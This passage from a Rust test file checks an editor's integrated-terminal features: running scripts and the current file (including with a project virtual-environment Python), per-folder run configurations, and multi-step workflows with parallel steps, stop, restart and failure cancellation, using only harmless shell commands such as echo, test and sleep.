    app.config.terminal_enabled = Some(false);
    assert!(!offered(&mut app, "build.sh"));
    app.config.terminal_enabled = Some(true);

    // 脚本开着且有未保存的修改：先保存再运行。
    let script = root.join("build.sh");
    app.open_path(&script);
    app.run(inlay_editor::Command::Insert("# edited\n".into()));
    assert!(app.editor.active().unwrap().is_dirty());
    app.run_script(&script);
    app.relayout();
    assert!(!app.editor.active().unwrap().is_dirty());
    let saved = std::fs::read_to_string(&script).unwrap();
    assert!(saved.starts_with("# edited"), "{saved}");
    assert_eq!(app.terminal.tabs[0].label(), "build.sh");
    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn { args, cwd, .. }) =
        sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    let line = String::from_utf8_lossy(args.last().unwrap());
    assert!(
        line.starts_with("sh ") && line.ends_with("build.sh"),
        "{line}"
    );
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());
    clean(&dir);
}

/// 「运行当前文件」：当前标签是能运行的文件时列出，标签栏右端显示运行按钮，标签页的右键菜单列出
/// 「在终端中运行」；Python 脚本用项目虚拟环境中的解释器，工作目录是脚本所在的目录。其他文件都
/// 不显示，直接执行命令时在状态栏说明原因。
#[cfg(unix)]
#[test]
fn the_current_file_runs_in_the_terminal() {
    use crate::app::input::context_menu::MenuTarget;
    use crate::keymap::Action;

    let dir = sample_folder("run-file");
    std::fs::create_dir_all(dir.join("tools")).unwrap();
    std::fs::write(dir.join("tools/hello.py"), "print('hi')\n").unwrap();
    std::fs::create_dir_all(dir.join(".venv")).unwrap();
    std::fs::write(dir.join(".venv/pyvenv.cfg"), "").unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.relayout();
    let log = app.attach_recording_helper(&dir);
    let root = app.editor.root().unwrap().to_path_buf();
    let offered_on_tab = |app: &mut App| {
        let id = app.editor.active().unwrap().id;
        app.open_context_menu(MenuTarget::Tab(id), (0.0, 0.0));
        let commands = menu_commands(app);
        app.overlays.context_menu = None;
        commands.iter().any(|(c, _)| *c == MenuCommand::RunScript)
    };

    paint(&mut app);
    assert_eq!(app.layout.run_file.w, 0.0);
    assert!(!app.action_available(Action::RunCurrentFile));
    assert!(!offered_on_tab(&mut app));
    app.run_active_file();
    let status = app.status_text().map(|s| s.into_owned());
    assert_eq!(
        status.as_deref(),
        Some("无法在终端中运行「short.rs」：不支持此类文件")
    );

    let script = root.join("tools/hello.py");
    app.open_path(&script);
    paint(&mut app);
    assert!(app.action_available(Action::RunCurrentFile));
    assert!(offered_on_tab(&mut app));
    assert!(app.layout.run_file.w > 0.0);
    app.config.terminal_enabled = Some(false);
    paint(&mut app);
    assert!(!app.action_available(Action::RunCurrentFile));
    assert!(!offered_on_tab(&mut app));
    assert_eq!(app.layout.run_file.w, 0.0);
    app.config.terminal_enabled = Some(true);
    paint(&mut app);

    let button = app.layout.run_file;
    let at = (button.x + button.w / 2.0, button.y + button.h / 2.0);
    app.on_mouse_move(at.0, at.1);
    assert_eq!(app.pointer.hover, Hover::RunFile);
    crate::app::snapshot::click(&mut app, at);
    app.relayout();
    assert_eq!(app.terminal.tabs[0].label(), "hello.py");
    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn { args, cwd, .. }) =
        sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    let line = String::from_utf8_lossy(args.last().unwrap());
    let python = line.starts_with("../.venv/bin/python ");
    assert!(python && line.ends_with("tools/hello.py"), "{line}");
    assert_eq!(cwd, root.join("tools").to_str().unwrap().as_bytes());
    clean(&dir);
}

/// 附加的目录有自己的配置：依次列出、加上目录名区分，在所属的目录中运行；同名的配置互不替换，
/// 选中的配置连同所属的目录记入现场。
#[test]
fn each_folder_lists_and_runs_its_own_configs() {
    let (mut app, dir, log) = app_with_configs("run-folders");
    let other = sample_folder("run-folders-other");
    std::fs::create_dir_all(other.join(".inlay")).unwrap();
    let file = r#"{"configurations": [{"name": "api", "command": "make", "cwd": "src", "env": {"MODE":"test"}}]}"#;
    std::fs::write(other.join(".inlay/run.json"), file).unwrap();
    app.add_folder(&other);
    assert_eq!(app.run.list.len(), 3);
    let title = app.menu_label(MenuCommand::RunSelect(2)).title;
    assert!(title.starts_with("run-folders-other") && title.ends_with("api"));

    run_current(&mut app);
    app.select_run_config(2);
    run_current(&mut app);
    assert_eq!(
        app.terminal.tabs.len(),
        2,
        "同名的配置不替换另一个目录的标签"
    );
    assert_eq!(app.terminal.tabs[1].label(), title);
    let cwds: Vec<Vec<u8>> = (app.sent_to_helper(&log).into_iter())
        .filter_map(|m| match m {
            ToHelper::Spawn { cwd, .. } => Some(cwd),
            _ => None,
        })
        .collect();
    assert_eq!(cwds[1], other.join("src").to_str().unwrap().as_bytes());
    assert_eq!(app.session_run(), (Some("api".into()), Some(other.clone())));

    clean(&dir);
    clean(&other);
}

#[test]
fn run_in_a_background_pane_stops_and_restarts_without_losing_its_sibling() {
    let (mut app, dir, log) = app_with_configs("run-pane");
    run_current(&mut app);
    let task = app.terminal.tab().unwrap().id;
    app.split_terminal();
    app.relayout();
    let shell = app.terminal.tab().unwrap().id;
    assert_ne!(shell, task);
    assert!(app.run_config_running());
    app.stop_current_config();
    assert!(
        app.sent_to_helper(&log)
            .iter()
            .any(|msg| { matches!(msg, ToHelper::Stop { tab } if *tab == task) })
    );
    app.terminal_message(FromHelper::Exited {
        tab: task,
        code: 130,
    });
    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    let tab = app.terminal.tab().unwrap();
    assert_eq!(tab.pane_count(), 2);
    assert!(tab.panes().any(|pane| pane.id == shell));
    assert!(!tab.panes().any(|pane| pane.id == task));
    assert!(app.run_config_running());
    clean(&dir);
}

#[test]
fn queued_run_is_replaceable_and_can_be_stopped_before_spawn() {
    let (mut app, dir, _) = app_with_configs("run-pending");
    let _prior = app.hold_terminal_reap();
    app.terminal_helper_gone();
    run_current(&mut app);
    run_current(&mut app);
    assert!(app.run_config_running());
    assert_eq!(app.terminal.run_waiting(), 1);
    app.stop_current_config();
    assert!(!app.run_config_running());
    assert_eq!(app.terminal.run_waiting(), 0);
    clean(&dir);
}

const WORKFLOW: &str = r#"{"configurations":[
    {"name":"verify","steps":["prepare",["unit","lint"],"publish"]},
    {"name":"prepare","command":"echo prepare"},
    {"name":"unit","command":"echo unit","cwd":"src","env":{"CHECK":"test"}},
    {"name":"lint","command":"echo lint"},
    {"name":"publish","command":"echo publish"}
]}"#;

fn start_workflow(name: &str) -> (App, std::path::PathBuf, std::path::PathBuf) {
    let (mut app, dir, log) = app_with_configs(name);
    std::fs::write(dir.join(".inlay/run.json"), WORKFLOW).unwrap();
    app.reload_run_configs();
    run_current(&mut app);
    assert!(app.run_config_running());
    assert_eq!(spawned(&app.sent_to_helper(&log)), 1);
    assert_eq!(
        app.run.current().unwrap().summary(),
        "prepare → unit + lint → publish"
    );
    let id = app.terminal.tabs[0].id;
    app.terminal_message(FromHelper::Exited { tab: id, code: 0 });
    assert_eq!(spawned(&app.sent_to_helper(&log)), 3);
    assert_eq!(app.terminal.tabs.len(), 3);
    (app, dir, log)
}

#[test]
fn workflow_waits_for_all_steps_and_uses_the_approved_snapshot() {
    let (mut app, dir, log) = start_workflow("workflow-passing");
    let (unit, lint) = (app.terminal.tabs[1].id, app.terminal.tabs[2].id);
    let sent = app.sent_to_helper(&log);
    assert!(sent.iter().any(|m|matches!(m,ToHelper::Spawn{tab,cwd,env,..} if
        *tab == unit && cwd.ends_with(b"/src") && env.iter().any(|(k,v)| k == b"CHECK" && v == b"test"))));
    app.terminal_message(FromHelper::Exited { tab: lint, code: 0 });
    assert_eq!(spawned(&app.sent_to_helper(&log)), 3);
    std::fs::write(
        dir.join(".inlay/run.json"),
        WORKFLOW.replace("echo publish", "changed command"),
    )
    .unwrap();
    app.reload_run_configs();
    app.terminal_message(FromHelper::Exited { tab: unit, code: 0 });
    let sent = app.sent_to_helper(&log);
    assert_eq!(spawned(&sent), 4);
    assert!(
        sent.iter()
            .any(|m| matches!(m,ToHelper::Spawn{args,..} if args.last().unwrap()==b"echo publish"))
    );
    assert!(app.run_config_running());
    let last = app.terminal.tabs[3].id;
    app.terminal_message(FromHelper::Exited { tab: last, code: 0 });
    assert!(!app.run_config_running());
    clean(&dir);
}

#[test]
fn workflow_failure_or_stop_cancels_peers_and_later_stages() {
    for stop in [false, true] {
        let (mut app, dir, log) = start_workflow(if stop {
            "workflow-stop"
        } else {
            "workflow-error"
        });
        let unit = app.terminal.tabs[1].id;
        let lint = app.terminal.tabs[2].id;
        if stop {
            app.stop_current_config();
            assert!(
                app.sent_to_helper(&log)
                    .iter()
                    .any(|m| matches!(m,ToHelper::Stop{tab} if *tab==unit))
            );
        }
        app.terminal_message(FromHelper::Exited { tab: unit, code: 1 });
        assert!(
            app.sent_to_helper(&log)
                .iter()
                .any(|m| matches!(m,ToHelper::Stop{tab} if *tab==lint))
        );
        app.terminal_message(FromHelper::Exited { tab: lint, code: 0 });
        assert!(!app.run_config_running());
        assert_eq!(spawned(&app.sent_to_helper(&log)), 3);
        clean(&dir);
    }
}

#[test]
fn closing_a_workflow_pane_during_restart_cancels_the_pending_launch() {
    let (mut app, dir, log) = start_workflow("workflow-close-on-restart");
    let unit = app.terminal.tabs[1].id;
    let lint = app.terminal.tabs[2].id;
    run_current(&mut app);
    app.confirmed_terminal_close(unit, false);
    app.terminal_message(FromHelper::Exited {
        tab: lint,
        code: 130,
    });
    app.relayout();
    assert!(!app.run_config_running());
    assert_eq!(spawned(&app.sent_to_helper(&log)), 3);
    clean(&dir);
}

#[test]
fn workflow_restart_waits_for_old_processes_to_exit() {
    let (mut app, dir, log) = start_workflow("workflow-restart");
    let unit = app.terminal.tabs[1].id;
    let lint = app.terminal.tabs[2].id;
    run_current(&mut app);
    app.terminal_message(FromHelper::Exited {
        tab: lint,
        code: 130,
    });
    assert_eq!(spawned(&app.sent_to_helper(&log)), 3);
    app.terminal_message(FromHelper::Exited {
        tab: unit,
        code: 130,
    });
    assert_eq!(spawned(&app.sent_to_helper(&log)), 4);
    assert_eq!(
        app.terminal
            .tab()
            .unwrap()
            .run
            .as_ref()
            .unwrap()
            .config
            .name,
        "prepare"
    );
    assert!(app.run_config_running());
    clean(&dir);
}

/// 真实辅助进程回传各个退出码，确认并行屏障、工作目录和出错时终止同组程序。
#[test]
#[ignore = "需要先构建 inlay-pty 并设置 INLAY_PTY"]
fn workflow_runs_to_completion_in_a_real_terminal() {
    let dir = sample_folder("workflow-live");
    std::fs::create_dir_all(dir.join(".inlay")).unwrap();
    std::fs::create_dir_all(dir.join("sub")).unwrap();
    let file = r#"{"configurations":[
        {"name":"verify","steps":["prepare",["unit","lint"],"publish"]},
        {"name":"prepare","command":"echo prepare > prepared"},
        {"name":"unit","command":"test -f ../prepared && echo \"$FOO\" > tested","cwd":"sub","env":{"FOO":"worked"}},
        {"name":"lint","command":"test -f prepared && echo lint > linted"},
        {"name":"publish","command":"test -f linted && cat sub/tested > published"}
    ]}"#;
    let path = dir.join(".inlay/run.json");
    std::fs::write(&path, file).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.config.terminal_shell = Some("/bin/sh".into());
    let run = |app: &mut App| {
        app.reload_run_configs();
        run_current(app);
        assert!(app.run_config_running());
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        while app.run_config_running() {
            assert!(std::time::Instant::now() < deadline);
            std::thread::sleep(std::time::Duration::from_millis(20));
            app.poll_terminal();
            paint(app);
            app.after_terminal_frame();
        }
    };
    run(&mut app);
    let result = dir.join("published");
    assert_eq!(std::fs::read_to_string(&result).unwrap(), "worked\n");
    std::fs::remove_file(&result).unwrap();
    std::fs::write(
        &path,
        file.replace("test -f prepared && echo lint > linted", "sleep 60")
            .replace("test -f ../prepared", "exit 3"),
    )
    .unwrap();
    run(&mut app);
    assert!(!result.exists());
    assert!(app.terminal.tabs.iter().any(|tab| tab.stopped));
    app.close_all_terminal_tabs();
    clean(&dir);
}

mod services;
